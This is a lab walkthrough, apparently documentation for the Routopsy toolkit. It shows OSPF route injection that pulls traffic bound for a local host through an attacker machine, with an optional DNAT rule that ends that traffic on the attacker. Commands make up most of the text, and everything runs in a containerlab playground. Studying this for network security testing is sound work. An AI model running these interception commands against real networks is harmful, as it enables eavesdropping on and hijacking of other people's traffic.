# Local-subnet intercept walkthrough (`--inject-local` / `--redirect-local`)

These attacks intercept traffic **destined to a host on the attacker's own
subnet**, arriving from the rest of the network — useful when you can't PitM a
victim directly but can still influence routing.

## Topology

```
   S 10.81.81.50 ──[clabremote]── R1 ──[clablocal]── H 10.80.80.50
   (remote src)                 eth2│eth1            (local host)
                            10.81.81.1 10.80.80.1        │
                                                    attacker (host)
                                                    10.80.80.254 on clablocal
```

`R1` runs OSPF on both subnets. `S` reaches `H` through `R1`. The attacker is on
`H`'s subnet (`clablocal`). Goal: pull `S → H` traffic through the attacker.

## Why two routers (the clever bit)

A plain `--inject` of `H/32` would make the attacker's *own* router install that
route too, pointing `H` at itself — leaving it no way to reach the real `H` to
forward on. So `-local` uses two:

- **inner** (`routopsy-peer-frr`, on `docker0`) originates `H/32` into OSPF.
- **outer** (`routopsy-frr`, host-networked, peering `R1`) re-advertises it so
  `R1` routes `H` via the attacker, but a route-map (`ip protocol ospf route-map`)
  stops the attacker host from installing `H/32` — so it keeps its connected
  route to the real `H` and forwards the intercepted traffic on.

## 1. Deploy

```bash
cd playground/containerlab/local
./deploy.sh
```

Baseline — `R1` reaches `H` directly and `S → H` works:

```bash
sudo docker exec clab-routopsylocal-r1 vtysh -c "show ip route 10.80.80.50"   # directly connected, eth1
sudo docker exec clab-routopsylocal-s ping -c2 10.80.80.50                     # works
```

## 2. inject-local (transparent intercept)

```bash
cd ../../../routopsy-toolkit
sudo .venv/bin/python main.py --interface clablocal --protocol ospf \
     --inject-local 10.80.80.50/32 --target 10.80.80.1 --scan-timeout 15
```

Give it ~1–2 min (the attack builds a second OSPF adjacency over `docker0`;
on a broadcast segment the DR election alone is ~40s). Then on `R1`:

```bash
sudo docker exec clab-routopsylocal-r1 vtysh -c "show ip route 10.80.80.50"
#   O>* 10.80.80.50/32 [110/0] via 10.80.80.254, eth1      <-- via the attacker
```

`H` is still reachable (`S` can still ping it), but the traffic now transits the
attacker — watch it arrive on the attacker:

```bash
sudo tcpdump -ni clablocal 'icmp and src 10.81.81.50'   # while S pings H
```

## 3. redirect-local (terminate on the attacker)

Same, but a DNAT rule rewrites the intercepted traffic's destination to the
attacker, so it stops there instead of being forwarded to the real `H`:

```bash
sudo .venv/bin/python main.py --interface clablocal --protocol ospf \
     --redirect-local 10.80.80.50/32 --target 10.80.80.1 --scan-timeout 15
# confirm the DNAT:
sudo iptables -t nat -S PREROUTING | grep 10.80.80.50
#   -A PREROUTING -m iprange --dst-range 10.80.80.50-10.80.80.50 -j DNAT --to-destination 10.80.80.254
```

## 4. Clean up

```bash
sudo .venv/bin/python main.py --interface clablocal --protocol ospf --clean --target 10.80.80.1
cd ../playground/containerlab/local && ./destroy.sh
```

## Notes

- Routopsy enables `net.ipv4.ip_forward` for the attack and restores it on
  `--clean`; without forwarding the intercept would black-hole.
- `R1` deliberately uses **default** OSPF hello/dead timers. The attack's
  `docker0` adjacency adopts the victim's timers, which must match the
  attacker's defaults — fast hellos on the victim would stop that adjacency
  forming (real networks use the defaults, so this only matters in a lab).
